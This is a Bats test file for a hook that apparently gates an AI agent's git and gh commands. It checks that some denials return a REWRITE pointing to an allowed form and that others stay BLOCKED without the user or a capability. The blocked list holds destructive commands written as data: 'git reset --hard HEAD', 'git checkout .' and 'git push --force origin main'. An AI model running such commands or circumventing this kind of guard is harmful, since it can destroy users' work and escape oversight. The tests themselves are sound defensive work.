@test "a denial that names an allowed form of the same action is a REWRITE" {
    local c
    for c in \
        '|git add .' \
        '|git restore .' \
        '|git checkout -- .' \
        '|git rm -r build' \
        'push|git push origin $(git branch --show-current)' \
        'branch|git switch $b' \
        'pr|gh pr create --title "add a thing" --body "text"' \
        'pr|gh pr create --title "feat: x" --body "Generated with a robot"' \
        'pr|gh pr create --title "feat: x" --body-file notes.md' \
        'issue|gh issue create --title "x" --body "$(date)"'; do
        AGENT_UNFENCE=${c%%|*} run fire "${c#*|}"
        [ "$status" -eq 2 ] || { echo "allowed: $c"; false; }
        [[ "$output" == REWRITE:* ]] || { echo "not a rewrite: $c -> $output"; false; }
    done
}

@test "a denial that needs the user or a capability stays BLOCKED" {
    local c
    for c in \
        '|git push origin main' \
        '|git reset --hard HEAD' \
        '|git checkout .' \
        '|gh pr create --title "feat: x" --body "text"' \
        'push|git push --force origin main' \
        'pr|gh pr create -R other/repo --title "feat: x" --body "text"' \
        'pr|gh pr edit 1 --add-reviewer someone'; do
        AGENT_UNFENCE=${c%%|*} run fire "${c#*|}"
        [ "$status" -eq 2 ] || { echo "allowed: $c"; false; }
        [[ "$output" == BLOCKED:* ]] || { echo "not blocked: $c -> $output"; false; }
    done
}
